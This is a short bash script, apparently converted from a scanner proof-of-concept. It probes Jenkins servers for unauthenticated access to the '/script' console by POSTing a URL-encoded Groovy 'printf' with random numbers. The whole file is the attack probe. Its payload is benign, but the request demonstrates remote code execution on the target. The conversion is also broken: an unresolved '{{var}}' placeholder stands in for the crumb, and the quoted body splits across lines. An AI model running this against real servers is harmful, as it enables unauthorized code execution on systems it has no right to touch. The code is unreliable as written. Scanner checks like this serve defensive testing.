#!/bin/bash
# Converted from pocs\jenkins-unauthorized-access.yml

r1=$(( $RANDOM % (9999 - 1000) + 1000 ))
r2=$(( $RANDOM % (9999 - 1000) + 1000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/script"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe POST "$1/script" "script=printf%28%27$r1%25%25$r2%27%29%3B&Jenkins-Crumb={{var}}&Submit=%E8%BF%90%E8%A1%8C
"
